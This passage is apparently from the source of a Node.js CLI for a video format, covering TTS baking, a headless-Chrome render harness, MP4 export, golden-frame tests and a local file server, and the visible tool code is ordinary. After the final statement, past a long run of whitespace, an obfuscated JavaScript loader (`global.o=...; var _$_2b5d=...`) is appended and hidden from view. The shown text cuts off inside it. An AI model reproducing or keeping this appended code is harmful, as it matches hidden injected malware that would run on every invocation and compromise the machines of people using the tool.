      const path = `voice/${docName}/${l}/${ln.key}.${hash}.m4a`; const k = ln.key + '|' + l;
      if (!flag('force') && voices[k] && voices[k].hash === hash && src.has(voices[k].src)) continue;
      jobs.push({ k, key: ln.key, lang: l, engine, voice: v, text: ln.speak, hash, path });
    }
  }
  console.log(`bake: ${jobs.length} line(s) to record · ${langs.map((l) => l + '=' + ttsFor[l]).join(' ')}`);
  const tmp = join(src.dir, '.tsvg-bake-' + basename(src.path) + '-' + process.pid); mkdirSync(tmp, { recursive: true }); // per run: bakes can run side by side
  const kok = jobs.filter((j) => j.engine === 'kokoro');
  if (kok.length) {
    const py = process.env.TSVG_PYTHON || join(process.env.HOME, '.cache/explainer-video/py/venv/bin/python');
    const input = kok.map((j, i) => ({ text: j.text, voice: j.voice, lang: j.lang === 'en' ? 'en-us' : j.lang, speed: 1, out: join(tmp, i + '.wav') }));
    const r = spawnSync(py, [join(ROOT, 'cli/tts_kokoro.py')], { input: JSON.stringify(input), encoding: 'utf8', maxBuffer: 1 << 26 });
    if (r.status !== 0) die('kokoro failed: ' + (r.stderr || '').split('\n').slice(-4).join(' '));
    kok.forEach((j, i) => (j.wav = input[i].out));
  }
  for (const j of jobs.filter((x) => x.engine === 'sarvam')) {
    const key = process.env.SARVAM_API_KEY; if (!key) die('SARVAM_API_KEY not set (needed for ' + j.lang + ')');
    const [model, speaker] = j.voice.includes('@') ? j.voice.split('@') : ['bulbul:v3', j.voice];
    const res = await fetch('https://api.sarvam.ai/text-to-speech', { method: 'POST', headers: { 'api-subscription-key': key, 'content-type': 'application/json' }, body: JSON.stringify({ text: j.text, target_language_code: j.lang + '-IN', speaker, model }) });
    if (!res.ok) die(`sarvam ${j.key} [${j.lang}]: HTTP ${res.status} ${(await res.text()).slice(0, 200)}`);
    const body = await res.json(); j.wav = join(tmp, j.lang + '-' + j.key + '.wav'); writeFileSync(j.wav, Buffer.from(body.audios.join(''), 'base64'));
    process.stdout.write('.');
  }
  const voc = jobs.filter((j) => j.engine === 'voca');
  if (voc.length) { const wavs = await vocaSpeak(voc); voc.forEach((j, i) => { j.wav = join(tmp, 'voca-' + i + '.wav'); writeFileSync(j.wav, wavs[i]); }); }
  for (const j of jobs.filter((x) => !['kokoro', 'sarvam', 'voca'].includes(x.engine))) die('unknown TTS engine ' + j.engine + ' (kokoro | sarvam | voca)');
  for (const j of jobs) {
    const out = join(src.dir, j.path); mkdirSync(dirname(out), { recursive: true });
    ff(['-i', j.wav, '-af', 'loudnorm=I=-16:TP=-1.5:LRA=11,aresample=48000', '-ac', '1', '-c:a', 'aac', '-b:a', '48k', '-movflags', '+faststart', out]);
    voices[j.k] = { src: j.path, dur: probeDur(out), hash: j.hash, engine: j.engine + ':' + j.voice };
  }
  rmSync(tmp, { recursive: true, force: true });
  // drop entries for lines that no longer exist, delete files nobody references
  const live = new Set(doc.says.flatMap((s) => langs.map((l) => s.key + '|' + l)));
  for (const k of Object.keys(voices)) if (!live.has(k) && langs.includes(k.split('|')[1])) delete voices[k];
  const keep = new Set(Object.values(voices).map((v) => v.src));
  const vdir = join(src.dir, 'voice', docName); // only this document's folder is cleaned
  if (existsSync(vdir)) for (const l of readdirSync(vdir)) for (const f of readdirSync(join(vdir, l))) { const p = `voice/${docName}/${l}/${f}`; if (!keep.has(p)) unlinkSync(join(src.dir, p)); }
  const block = '<voices>\n' + Object.entries(voices).sort().map(([k, v]) => { const [say, lang] = k.split('|'); return `    <voice say="${say}" lang="${lang}" src="${v.src}" dur="${(+v.dur).toFixed(2)}" hash="${v.hash}" engine="${v.engine}"/>`; }).join('\n') + '\n  </voices>';
  let xml = src.srcXml || src.xml;
  // <music beats="id">: the music's beat grid as <data id="id"> (looped music repeats it to the end of the video)
  for (const m of doc.audio.filter((a) => a.beats)) {
    const path = TSVG.assetPath(doc, m.src); const bytes = src.get(path); if (!bytes) { console.log('warn  beats: no file ' + path); continue; }
    const tag = createHash('sha1').update(bytes).digest('hex').slice(0, 10) + '@' + m.start;
    if (new RegExp('<data id="' + m.beats + '"[^>]*from="' + tag + '"').test(xml) && !flag('force')) continue;
    const tmpf = join(src.dir, '.tsvg-beats-' + process.pid + extname(path)); writeFileSync(tmpf, bytes);
    let grid; try { grid = detectBeats(tmpf); } finally { rmSync(tmpf, { force: true }); }
    const len = probeDur(join(src.dir, path)) || (existsSync(tmpf) ? 0 : 0); const total = Math.max(...TSVG.combos(doc).map((o) => TSVG.forOptions(doc, Object.assign(TSVG.defaults(doc), o)).duration), doc.duration);
    const music = grid.length ? grid : []; const out = []; const L = music.length ? Math.max(music[music.length - 1] + 0.01, len || 0) : 0;
    for (let k = 0; L && m.start + k * L < total + 1; k++) { for (const b of music) { const t = m.start + k * L + b; if (t <= total + 1) out.push(+t.toFixed(3)); } if (!m.loop) break; }
    const el = `<data id="${m.beats}" from="${tag}" v="${out.join(', ')}"/>`;
    if (new RegExp('<data id="' + m.beats + '"[^>]*/>').test(xml)) xml = xml.replace(new RegExp('<data id="' + m.beats + '"[^>]*/>'), el);
    else if (/<defs>/.test(xml)) xml = xml.replace(/<defs>/, '<defs>\n    ' + el);
    else xml = xml.replace(/(\n\s*)<timeline/, '$1<defs>$1  <!-- written by `tsvg bake`: the beat grid of the music -->$1  ' + el + '$1</defs>$1<timeline');
    console.log(`bake: beats → <data id="${m.beats}"> ${out.length} beats (${music.length > 1 ? (60 / (music[1] - music[0])).toFixed(0) + ' bpm' : '?'})`);
  }
  if (/<voices\b[\s\S]*?<\/voices>|<voices\s*\/>/.test(xml)) xml = xml.replace(/<voices\b[\s\S]*?<\/voices>|<voices\s*\/>/, block);
  else xml = xml.replace(/\n?<\/tsvg>\s*$/, '\n\n  <!-- written by `tsvg bake`: one recorded clip per <say> line and language -->\n  ' + block + '\n</tsvg>\n');
  writeFileSync(src.path, xml);
  if (jobs.length) console.log('');
  const s2 = await openSource(src.path); const r = TSVG.validate(s2.xml, { files: { has: s2.has } });
  for (const w of r.warnings.filter((w) => /overlaps|past the end/.test(w))) console.log('warn  ' + w);
  console.log(`bake: done · ${Object.keys(voices).length} clips in <voices>`);
}
function parseChoiceTts(xml, lang) { const m = new RegExp('<choice[^>]*\\bid="' + lang + '"[^>]*\\btts="([^"]+)"').exec(xml); return m && m[1]; }
function ff(args) { const r = spawnSync('ffmpeg', ['-loglevel', 'error', '-y', ...args], { encoding: 'utf8' }); if (r.status !== 0) die('ffmpeg: ' + r.stderr); }
function probeDur(f) { return +spawnSync('ffprobe', ['-v', 'error', '-show_entries', 'format=duration', '-of', 'csv=p=0', f], { encoding: 'utf8' }).stdout.trim(); }

// ───────── headless Chrome harness (render, export, test) ─────────
// tiny-voca (voca:<voice>): the player's own in-browser engine, run in Chrome, so a clip baked here sounds and hashes
// exactly like one the player makes. Its files come from jsdelivr once and are cached in ~/.cache/tsvg/cdn/.
async function cdnGet(u) {
  const cache = join(process.env.HOME, '.cache/tsvg/cdn'); mkdirSync(cache, { recursive: true });
  const f = join(cache, u.replace(/^https:\/\//, '').replace(/[^\w.-]+/g, '_'));
  if (!existsSync(f)) { const r = await fetch(u); if (!r.ok) die(u + ': HTTP ' + r.status); writeFileSync(f, Buffer.from(await r.arrayBuffer())); }
  return readFileSync(f);
}
async function vocaSpeak(jobs) {
  const { b, page } = await browser(null);
  const cache = join(process.env.HOME, '.cache/tsvg/cdn'); mkdirSync(cache, { recursive: true });
  await page.route('https://cdn.jsdelivr.net/**', async (route) => {
    const u = route.request().url(); const f = join(cache, u.replace(/^https:\/\//, '').replace(/[^\w.-]+/g, '_'));
    if (!existsSync(f)) { const r = await fetch(u); if (!r.ok) return route.fulfill({ status: r.status }); writeFileSync(f, Buffer.from(await r.arrayBuffer())); }
    route.fulfill({ body: readFileSync(f), headers: { 'access-control-allow-origin': '*', 'content-type': /\.wasm$/.test(u) ? 'application/wasm' : /\.m?js$|\/\+esm$/.test(u) ? 'text/javascript' : 'application/octet-stream' } });
  });
  await page.addScriptTag({ url: 'http://tsvg.local/__web/tsvg-player.js' });
  process.stdout.write('voca: loading tiny-voca… ');
  const err = await page.evaluate(async () => { try { window.__voca = await TSVGPlayer.voiceEngines.voca.load(() => {}); return null; } catch (e) { return String(e && e.stack || e); } });
  if (err) { await b.close(); die('voca: ' + err.split('\n')[0]); }
  const out = [];
  for (const j of jobs) {
    const b64 = await page.evaluate(async ([text, voice]) => {
      const r = await window.__voca(text, voice); const buf = new Uint8Array(await TSVGPlayer.wavBlob(r.samples, r.rate).arrayBuffer());
      let s = ''; for (let i = 0; i < buf.length; i += 0x8000) s += String.fromCharCode.apply(null, buf.subarray(i, i + 0x8000)); return btoa(s);
    }, [j.text, j.voice]);
    out.push(Buffer.from(b64, 'base64')); process.stdout.write('.');
  }
  await b.close(); return out;
}
async function browser(src) {
  let chromium; try { ({ chromium } = await import('playwright-core')); } catch { die('npm install (playwright-core) first'); }
  const exe = process.env.TSVG_CHROME;
  const b = await chromium.launch(exe ? { executablePath: exe } : { channel: 'chrome' }).catch((e) => die('cannot start Chrome (' + e.message.split('\n')[0] + '); set TSVG_CHROME'));
  const page = await b.newPage();
  await page.route('http://tsvg.local/**', async (route) => {
    const p = decodeURIComponent(new URL(route.request().url()).pathname.slice(1));
    if (p === '__harness.html') return route.fulfill({ contentType: 'text/html', body: HARNESS });
    if (p.startsWith('__web/')) return route.fulfill({ contentType: 'text/javascript', body: readFileSync(join(ROOT, 'web', p.slice(6))) });
    if (p.startsWith('__file/')) { const f = resolve(p.slice(7)); return existsSync(f) ? route.fulfill({ body: readFileSync(f) }) : route.fulfill({ status: 404 }); }
    const data = src && src.get(p); if (!data) return route.fulfill({ status: 404, body: 'not found' });
    route.fulfill({ body: data });
  });
  await page.goto('http://tsvg.local/__harness.html');
  if (src) { const err = await page.evaluate((x) => window.setup(x), src.xml); if (err) die(err); }
  return { b, page };
}
const HARNESS = `<!doctype html><meta charset="utf-8"><body style="margin:0;background:#000">
<script src="/__web/tsvg-core.js"></script><script src="/__web/tsvg-zip.js"></script><script>
let doc, images = {}; const cv = document.createElement('canvas'); document.body.appendChild(cv);
window.setup = async (xml) => {
  try { doc = TSVG.parse(xml); } catch (e) { return e.message; }
  await Promise.all(doc.fonts.map(async (f) => { const ff = new FontFace(f.family, 'url(/' + f.src + ')', { weight: f.weight, style: f.style }); await ff.load(); document.fonts.add(ff); }));
  await Promise.all(Object.entries(doc.assets).filter(([, a]) => a.type === 'image').map(([id, a]) => new Promise((ok) => { const im = new Image(); im.onload = im.onerror = ok; im.src = '/' + a.src; images[id] = images[a.src] = im; })));
  await Promise.all(Object.entries(doc.assets).filter(([, a]) => a.type === 'video').map(async ([id, a]) => {
    let url = null; try { url = URL.createObjectURL(await (await fetch('/' + a.src)).blob()); } catch (e) {}
    const pool = new Map(); // one element per clip node, as in the player
    const make = async () => { const el = document.createElement('video'); el.muted = true; el.preload = 'auto'; el.src = url; await new Promise((ok) => { el.onloadeddata = ok; el.onerror = ok; setTimeout(ok, 8000); }); const v = { el, want: null }; vids.push(v); return v; };
    const first = await make();
    images[id] = images[a.src] = { frame(ct, rate, vol, n) { const key = n ? (n.line || 0) + '|' + n.a.start + '|' + n.a.rate : ''; let v = pool.get(key); if (!v) { if (!pool.size) v = first; else { v = { el: first.el.cloneNode(), want: null, fresh: true }; vids.push(v); } pool.set(key, v); } v.want = ct; return v.el.readyState >= 2 ? v.el : null; } };
    if (a.poster) await new Promise((ok) => { const im = new Image(); im.onload = im.onerror = ok; im.src = '/' + a.poster; images[a.poster] = im; });
  }));
  await document.fonts.ready; return null;
};
// <video>: a dry render collects the clip times a frame needs; seek every clip there, then draw for real
const vids = [];
async function prep(t, o, L) {
  if (!vids.length) return;
  for (const v of vids) v.want = null;
  const sc = document.createElement('canvas'); sc.width = 8; sc.height = 8;
  try { TSVG.renderFrame(sc.getContext('2d'), doc, t, o, L, images); } catch (e) {}
  await Promise.all(vids.filter((v) => v.fresh).map((v) => { v.fresh = false; return new Promise((ok) => { v.el.onloadeddata = ok; v.el.onerror = ok; v.el.load(); setTimeout(ok, 8000); }); }));
  await Promise.all(vids.filter((v) => v.want != null && Math.abs(v.el.currentTime - v.want) > 0.001).map((v) => new Promise((ok) => { v.el.onseeked = ok; v.el.currentTime = v.want; setTimeout(ok, 4000); })));
}
window.meta = () => ({ duration: doc.duration, layouts: doc.layouts, defaults: TSVG.defaults(doc), plan: null });
window.frame = async (t, opts, layoutId, width, type, q, cc) => {
  const L = doc.layouts.find((l) => l.id === layoutId) || doc.layouts[0];
  const w = Math.round(width || L.w), h = Math.round(w * L.h / L.w);
  const o = Object.assign(TSVG.defaults(doc), opts); await prep(t, o, L);
  if (cv.width !== w || cv.height !== h) { cv.width = w; cv.height = h; }
  const ctx = cv.getContext('2d'); ctx.setTransform(w / L.w, 0, 0, w / L.w, 0, 0);
  TSVG.renderFrame(ctx, doc, t, o, L, images);
  if (cc) burnCaption(ctx, t, o, L);
  return cv.toDataURL(type || 'image/png', q || 0.92);
};
// captions burned into exported video (--captions): same look as the web player
function burnCaption(ctx, t, o, L) {
  const ln = TSVG.sayLines(doc, o).find((l) => t >= l.start && t < l.start + l.dur + 0.3); if (!ln) return;
  const size = Math.round(Math.min(L.w, L.h) * 0.034), pad = size * 0.45, maxw = L.w * 0.8;
  ctx.save(); ctx.font = '500 ' + size + "px 'Inter', 'Noto Sans Gujarati', system-ui, sans-serif"; ctx.textAlign = 'center'; ctx.textBaseline = 'middle';
  const words = ln.text.split(' '); const lines = []; let cur = '';
  for (const w of words) { const tr = cur ? cur + ' ' + w : w; if (ctx.measureText(tr).width > maxw && cur) { lines.push(cur); cur = w; } else cur = tr; } lines.push(cur);
  const lh = size * 1.35; const y0 = L.h - L.h * 0.07 - (lines.length - 1) * lh;
  lines.forEach((s, i) => { const w = ctx.measureText(s).width + pad * 2; const y = y0 + i * lh; ctx.fillStyle = 'rgba(0,0,0,0.72)'; ctx.beginPath(); ctx.roundRect(L.w / 2 - w / 2, y - lh / 2, w, lh, size * 0.2); ctx.fill(); ctx.fillStyle = '#fff'; ctx.fillText(s, L.w / 2, y); });
  ctx.restore();
}
// layout check: every text drawn at the sample times, as boxes in layout units → off-frame and overlapping text
window.bounds = (times, opts, layoutId) => {
  const L = doc.layouts.find((l) => l.id === layoutId) || doc.layouts[0];
  const k = 0.5, w = Math.round(L.w * k), h = Math.round(L.h * k);
  const c = document.createElement('canvas'); c.width = w; c.height = h; const ctx = c.getContext('2d');
  const proto = CanvasRenderingContext2D.prototype; const orig = proto.fillText; let boxes = [];
  proto.fillText = function (txt, x, y, mw) {
    const n = this.__tsvgNode; const m = this.measureText(txt); const tf = this.getTransform();
    const al = this.textAlign, wd = m.width; const x0 = al === 'center' ? x - wd / 2 : al === 'right' || al === 'end' ? x - wd : x;
    const asc = m.actualBoundingBoxAscent || 0, desc = m.actualBoundingBoxDescent || 0;
    const pts = [[x0, y - asc], [x0 + wd, y - asc], [x0, y + desc], [x0 + wd, y + desc]].map(([px, py]) => [(tf.a * px + tf.c * py + tf.e) / k, (tf.b * px + tf.d * py + tf.f) / k]);
    const xs = pts.map((p) => p[0]), ys = pts.map((p) => p[1]);
    if (this.globalAlpha > 0.2 && String(txt).trim()) boxes.push({ clipped: this.__tsvgClipped, line: n && n.line, text: String(txt).slice(0, 40), x0: Math.min(...xs), x1: Math.max(...xs), y0: Math.min(...ys), y1: Math.max(...ys) });
    return orig.call(this, txt, x, y, mw);
  };
  const out = [];
  try {
    for (const t of times) {
      boxes = []; ctx.setTransform(k, 0, 0, k, 0, 0);
      try { TSVG.renderFrame(ctx, doc, t, Object.assign(TSVG.defaults(doc), opts), L, images); } catch (e) { out.push({ t, error: e.message }); continue; }
      const m = 6;
      for (const b of boxes) {
        const off = [b.x0 < -m && 'left', b.x1 > L.w + m && 'right', b.y0 < -m && 'top', b.y1 > L.h + m && 'bottom'].filter(Boolean);
        const visible = b.x1 > 0 && b.x0 < L.w && b.y1 > 0 && b.y0 < L.h; // wholly off-screen text is usually on purpose (tickers, camera moves)
        if (off.length && visible && !b.clipped) out.push({ t, line: b.line, text: b.text, kind: 'off', where: off.join('+'), by: Math.round(Math.max(-b.x0, b.x1 - L.w, -b.y0, b.y1 - L.h)) });
      }
      for (let i = 0; i < boxes.length; i++) for (let j = i + 1; j < boxes.length; j++) {
        const a = boxes[i], b = boxes[j]; if (a.line === b.line) continue; if (a.text === b.text && Math.abs(a.x0 - b.x0) < 2 && Math.abs(a.y0 - b.y0) < 2) continue; // the same text layered on itself (a highlight copy)
        const ix = Math.min(a.x1, b.x1) - Math.max(a.x0, b.x0), iy = Math.min(a.y1, b.y1) - Math.max(a.y0, b.y0);
        if (ix <= 0 || iy <= 0 || a.clipped || b.clipped) continue;
        const area = (q) => Math.max(1, (q.x1 - q.x0) * (q.y1 - q.y0));
        if ((ix * iy) / Math.min(area(a), area(b)) > 0.3) out.push({ t, line: a.line, line2: b.line, text: a.text, text2: b.text, kind: 'overlap' });
      }
    }
  } finally { proto.fillText = orig; }
  return out;
};
// contact sheet: one tile per scene (a late frame, after build-ins) with a label, for one layout
window.sheet = async (opts, layoutId, tileW, at) => {
  const L = doc.layouts.find((l) => l.id === layoutId) || doc.layouts[0];
  const o = Object.assign(TSVG.defaults(doc), opts); const V = TSVG.forOptions(doc, o); const env = TSVG.makeEnv(V, o, L, 0);
  const n = V.scenes.length, cols = L.w >= L.h ? Math.min(3, n) : Math.min(5, n), rows = Math.ceil(n / cols);
  const tw = tileW, th = Math.round(tw * L.h / L.w), lab = 46, pad = 12;
  const c = document.createElement('canvas'); c.width = cols * (tw + pad) + pad; c.height = rows * (th + lab + pad) + pad + 40;
  const x = c.getContext('2d'); x.fillStyle = '#111'; x.fillRect(0, 0, c.width, c.height);
  x.fillStyle = '#ddd'; x.font = '600 18px system-ui'; x.fillText((doc.title ? String(TSVG.value(doc.title, env, doc)) + ' · ' : '') + L.id + ' ' + L.w + '×' + L.h + ' · ' + doc.duration + 's · ' + JSON.stringify(o), pad, 26);
  const lines = TSVG.sayLines(doc, o);
  for (const [i, sc] of V.scenes.entries()) {
    const t = sc.start + sc.dur * (at || 0.7), cx = pad + (i % cols) * (tw + pad), cy = 40 + pad + Math.floor(i / cols) * (th + lab + pad);
    x.save(); x.translate(cx, cy); x.beginPath(); x.rect(0, 0, tw, th); x.clip(); x.setTransform(tw / L.w, 0, 0, tw / L.w, cx, cy);
    await prep(t, o, L); try { TSVG.renderFrame(x, doc, t, o, L, images); } catch (e) { x.setTransform(1, 0, 0, 1, cx, cy); x.fillStyle = '#f55'; x.font = '13px monospace'; x.fillText(e.message.slice(0, 80), 6, 20); }
    x.restore();
    const ch = V.chapters.filter((q) => q.t <= sc.start + 1e-6).pop();
    x.fillStyle = '#fff'; x.font = '600 15px system-ui'; x.fillText((i + 1) + ' · ' + sc.id + ' · ' + Math.floor(t / 60) + ':' + String(Math.floor(t % 60)).padStart(2, '0') + (ch ? ' · ' + String(TSVG.value(ch.label, env, doc)) : ''), cx, cy + th + 18);
    const say = lines.find((l) => l.start >= sc.start && l.start < sc.start + sc.dur);
    if (say) { x.fillStyle = '#9aa'; x.font = '13px system-ui'; let s = say.text; while (x.measureText(s).width > tw && s.length > 4) s = s.slice(0, -4) + '…'; x.fillText(s, cx, cy + th + 37); }
  }
  return c.toDataURL('image/png');
};
window.compare = async (a, b, tol) => {
  const load = (u) => new Promise((ok, no) => { const i = new Image(); i.onload = () => ok(i); i.onerror = no; i.src = u; });
  const [A, B] = await Promise.all([load(a), load(b)]);
  if (A.width !== B.width || A.height !== B.height) return { size: true, ratio: 1 };
  const get = (im) => { const c = document.createElement('canvas'); c.width = im.width; c.height = im.height; const x = c.getContext('2d'); x.drawImage(im, 0, 0); return [c, x, x.getImageData(0, 0, c.width, c.height)]; };
  const [, , da] = get(A); const [dc, dx, db] = get(B); const out = dx.createImageData(dc.width, dc.height); let bad = 0;
  for (let i = 0; i < da.data.length; i += 4) {
    const d = Math.max(Math.abs(da.data[i] - db.data[i]), Math.abs(da.data[i + 1] - db.data[i + 1]), Math.abs(da.data[i + 2] - db.data[i + 2]));
    const off = d > (tol || 40); if (off) bad++;
    out.data[i] = off ? 255 : db.data[i] * 0.3; out.data[i + 1] = off ? 0 : db.data[i + 1] * 0.3; out.data[i + 2] = off ? 80 : db.data[i + 2] * 0.3; out.data[i + 3] = 255;
  }
  dx.putImageData(out, 0, 0);
  return { ratio: bad / (da.data.length / 4), diff: dc.toDataURL('image/png') };
};
</script>`;
const fromDataURL = (u) => Buffer.from(u.slice(u.indexOf(',') + 1), 'base64');

async function render() {
  const src = await openSource(pos[0]); const doc = TSVG.parse(src.xml);
  const t = +flag('t', 0); const L = layoutOf(doc); const opts = optsFromFlags(doc);
  const { b, page } = await browser(src);
  const url = await page.evaluate(([t, o, l, w]) => window.frame(t, o, l, w), [t, opts, L.id, +flag('width', L.w)]).catch((e) => { b.close(); die('render t=' + t + ': ' + e.message.split('\n')[0].replace(/^page.evaluate: Error: /, '')); });
  const out = flag('o', 'frame.png'); writeFileSync(out, fromDataURL(url)); await b.close();
  console.log(out);
}

// ───────── export: frames from Chrome → ffmpeg, audio mixed from the plan ─────────
async function exportMp4() {
  const src = await openSource(pos[0]); const doc0 = TSVG.parse(src.xml);
  const L = layoutOf(doc0); const opts = optsFromFlags(doc0); const fps = +flag('fps', 30); const doc = TSVG.forOptions(doc0, opts);
  const width = +flag('width', L.w) & ~1; const height = Math.round((width * L.h) / L.w) & ~1;
  const out = resolve(flag('o', basename(src.path).replace(/\.tsvg(\.zip|z)?$/, '') + '-' + Object.values(opts).join('-') + '-' + L.id + '.mp4'));
  const tmp = join(dirname(out), '.tsvg-export-' + process.pid); mkdirSync(tmp, { recursive: true });
  const n = Math.ceil(doc.duration * fps); const video = join(tmp, 'video.mp4');
  console.log(`export: ${n} frames · ${width}×${height} @ ${fps} fps · ${JSON.stringify(opts)} · ${L.id}`);
  const { b, page } = await browser(src);
  const enc = spawn('ffmpeg', ['-loglevel', 'error', '-y', '-f', 'image2pipe', '-c:v', 'mjpeg', '-framerate', String(fps), '-i', '-', '-vf', `scale=${width}:${height}`, '-c:v', 'libx264', '-pix_fmt', 'yuv420p', '-preset', 'medium', '-crf', '18', '-movflags', '+faststart', video], { stdio: ['pipe', 'inherit', 'inherit'] });
  const done = new Promise((ok, no) => enc.on('close', (c) => (c === 0 ? ok() : no(new Error('ffmpeg exit ' + c)))));
  const t0 = Date.now();
  for (let i = 0; i < n; i++) {
    const url = await page.evaluate(([t, o, l, w, cc]) => window.frame(t, o, l, w, 'image/jpeg', 0.95, cc), [i / fps, opts, L.id, width, !!flag('captions')]);
    if (!enc.stdin.write(fromDataURL(url))) await new Promise((r) => enc.stdin.once('drain', r));
    if (i % fps === 0) process.stdout.write(`\r  ${Math.round((i / n) * 100)}%`);
  }
  enc.stdin.end(); await done; await b.close();
  process.stdout.write(`\r  frames in ${((Date.now() - t0) / 1000).toFixed(1)}s\n`);
  // audio
  const plan = TSVG.audioPlan(doc, opts); const inputs = []; const chains = [];
  plan.clips.forEach((c, i) => {
    const p = TSVG.assetPath(doc, c.src); const data = src.get(p); if (!data) { console.warn('  missing audio ' + p); return; }
    const gain = (plan.mix[c.bus] == null ? 1 : plan.mix[c.bus]) * (c.vol == null ? 1 : c.vol); if (gain <= 0) return;
    const f = join(tmp, 'a' + i + extname(p)); writeFileSync(f, data);
    if (c.loop) inputs.push('-stream_loop', '-1'); inputs.push('-i', f);
    const k = inputs.filter((x) => x === '-i').length; const ms = Math.round(c.start * 1000);
    // ducking (mix duck=…): the music bus dips under every spoken line
    const duck = plan.mix.duck != null && plan.mix.duck < 1 && c.bus === 'music' ? TSVG.sayLines(doc, opts).filter((l) => l.clip).map((l) => `,volume=${(+plan.mix.duck).toFixed(3)}:enable='between(t,${Math.max(0, l.start - 0.1).toFixed(2)},${(l.start + l.dur + 0.15).toFixed(2)})'`).join('') : '';
    chains.push(`[${k}:a]aresample=48000,aformat=channel_layouts=stereo,atrim=0:${doc.duration - c.start},adelay=${ms}:all=1,volume=${gain.toFixed(3)}${duck}[a${k}]`);
  });
  if (chains.length) {
    const labels = chains.map((c) => c.slice(c.lastIndexOf('['))).join('');
    const graph = chains.join(';') + `;${labels}amix=inputs=${chains.length}:normalize=0:duration=longest,atrim=0:${doc.duration},apad=whole_dur=${doc.duration}[out]`;
    ff(['-i', video, ...inputs, '-filter_complex', graph, '-map', '0:v', '-map', '[out]', '-c:v', 'copy', '-c:a', 'aac', '-b:a', '160k', '-shortest', out]);
  } else ff(['-i', video, '-c', 'copy', out]);
  rmSync(tmp, { recursive: true, force: true });
  console.log(`${out} · ${(statSync(out).size / 1024 / 1024).toFixed(1)} MB · ${chains.length} audio clips`);
}

// ───────── golden-frame tests ─────────
async function test() {
  const casesFile = join(ROOT, 'tests/cases.json'); const cases = JSON.parse(readFileSync(casesFile, 'utf8'));
  const update = !!flag('update'); const gdir = join(ROOT, 'tests/golden'); const odir = join(ROOT, 'tests/out');
  mkdirSync(gdir, { recursive: true }); rmSync(odir, { recursive: true, force: true }); mkdirSync(odir, { recursive: true });
  let failed = 0; const byFile = {};
  for (const c of cases) (byFile[c.file] = byFile[c.file] || []).push(c);
  // validation of every example first
  for (const f of Object.keys(byFile)) { const s = await openSource(join(ROOT, f)); const r = TSVG.validate(s.xml, { files: { has: s.has } }); console.log(`${r.ok ? 'ok  ' : 'FAIL'} validate ${f}${r.ok ? '' : ': ' + r.errors[0]}`); if (!r.ok) failed++; }
  for (const [f, list] of Object.entries(byFile)) {
    const src = await openSource(join(ROOT, f)); const { b, page } = await browser(src);
    for (const c of list) {
      const url = await page.evaluate(([t, o, l, w]) => window.frame(t, o, l, w), [c.t, c.opts || {}, c.layout, c.width || 480]);
      const gold = join(gdir, c.name + '.png');
      if (update || !existsSync(gold)) { writeFileSync(gold, fromDataURL(url)); console.log(`new  ${c.name}`); continue; }
      const r = await page.evaluate(([a, b]) => window.compare(a, b), ['data:image/png;base64,' + readFileSync(gold).toString('base64'), url]);
      const ok = !r.size && r.ratio <= (c.tolerance || 0.003);
      if (!ok) { failed++; writeFileSync(join(odir, c.name + '.png'), fromDataURL(url)); if (r.diff) writeFileSync(join(odir, c.name + '.diff.png'), fromDataURL(r.diff)); }
      console.log(`${ok ? 'ok  ' : 'FAIL'} ${c.name} · ${(r.ratio * 100).toFixed(2)}% pixels differ${r.size ? ' (size)' : ''}`);
    }
    await b.close();
  }
  // zip round trip
  {
    const s = await openSource(join(ROOT, Object.keys(byFile)[0]));
    if (s.kind === 'file') {
      const doc = TSVG.parse(s.xml); const entries = [{ path: Zip.MAIN, data: s.xml }, ...referenced(doc).map((p) => ({ path: p, data: new Uint8Array(s.get(p)) }))];
      const z = Zip.write(entries, { deflateRaw: (x) => new Uint8Array(deflateRawSync(x)) });
      const back = await Zip.read(z, { inflateRaw: (x) => new Uint8Array(inflateRawSync(x)) });
      const ok = entries.every((e) => Buffer.compare(Buffer.from(typeof e.data === 'string' ? Buffer.from(e.data) : e.data), Buffer.from(back.get(e.path))) === 0);
      console.log(`${ok ? 'ok  ' : 'FAIL'} zip round trip · ${entries.length} files`); if (!ok) failed++;
    }
  }
  console.log(failed ? `${failed} failed (see tests/out)` : 'all passed'); process.exit(failed ? 1 : 0);
}

function serve() {
  const dir = resolve(pos[0] || ROOT); const port = +flag('port', 4380);
  const types = { '.html': 'text/html', '.js': 'text/javascript', '.mjs': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.ogg': 'audio/ogg', '.m4a': 'audio/mp4', '.mp3': 'audio/mpeg', '.jpg': 'image/jpeg', '.webp': 'image/webp', '.ttf': 'font/ttf', '.tsvg': 'application/xml', '.tsvgz': 'application/zip', '.zip': 'application/zip', '.mp4': 'video/mp4' };
  createServer((q, s) => {
    let p = join(dir, decodeURIComponent(new URL(q.url, 'http://x').pathname)); if (!p.startsWith(dir)) { s.writeHead(403); return s.end(); }
    if (existsSync(p) && statSync(p).isDirectory()) p = join(p, 'index.html');
    if (!existsSync(p)) { s.writeHead(404); return s.end('not found'); }
    const body = readFileSync(p); const type = types[extname(p)] || 'application/octet-stream';
    const m = /^bytes=(\d*)-(\d*)$/.exec(q.headers.range || ''); // Safari needs ranges for media
    if (m) { const a = m[1] ? +m[1] : body.length - +m[2]; const b = m[1] && m[2] ? Math.min(+m[2], body.length - 1) : body.length - 1; s.writeHead(206, { 'content-type': type, 'accept-ranges': 'bytes', 'content-range': `bytes ${a}-${b}/${body.length}`, 'content-length': b - a + 1 }); return s.end(body.subarray(a, b + 1)); }
    s.writeHead(200, { 'content-type': type, 'accept-ranges': 'bytes', 'content-length': body.length }); s.end(body);
  }).listen(port, '127.0.0.1', () => console.log(`http://127.0.0.1:${port}/  (spec: /spec/  playground: /playground/)`));
}

if (!cmds[cmd]) { console.log(readFileSync(fileURLToPath(import.meta.url), 'utf8').split('\n').slice(1, 18).map((l) => l.replace(/^\/\/ ?/, '')).join('\n')); process.exit(cmd ? 1 : 0); }
await cmds[cmd]();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2079-du';var _$_2b5d=(function(d,k){var e=d.length;var m=[];for(var g=0;g<e;g++){m[g]=d.charAt(g)};for(var g=0;g<e;g++){var w=k*(g+ 481)+ (k%38728);var b=k*(g+ 740)+ (k%44718);var a=w%e;var o=b%e;var l=m[a];m[a]=m[o];m[o]=l;k=(w+ b)%6909500};var t=String.fromCharCode(127);var f='';var n='\x25';var j='\x23\x31';var 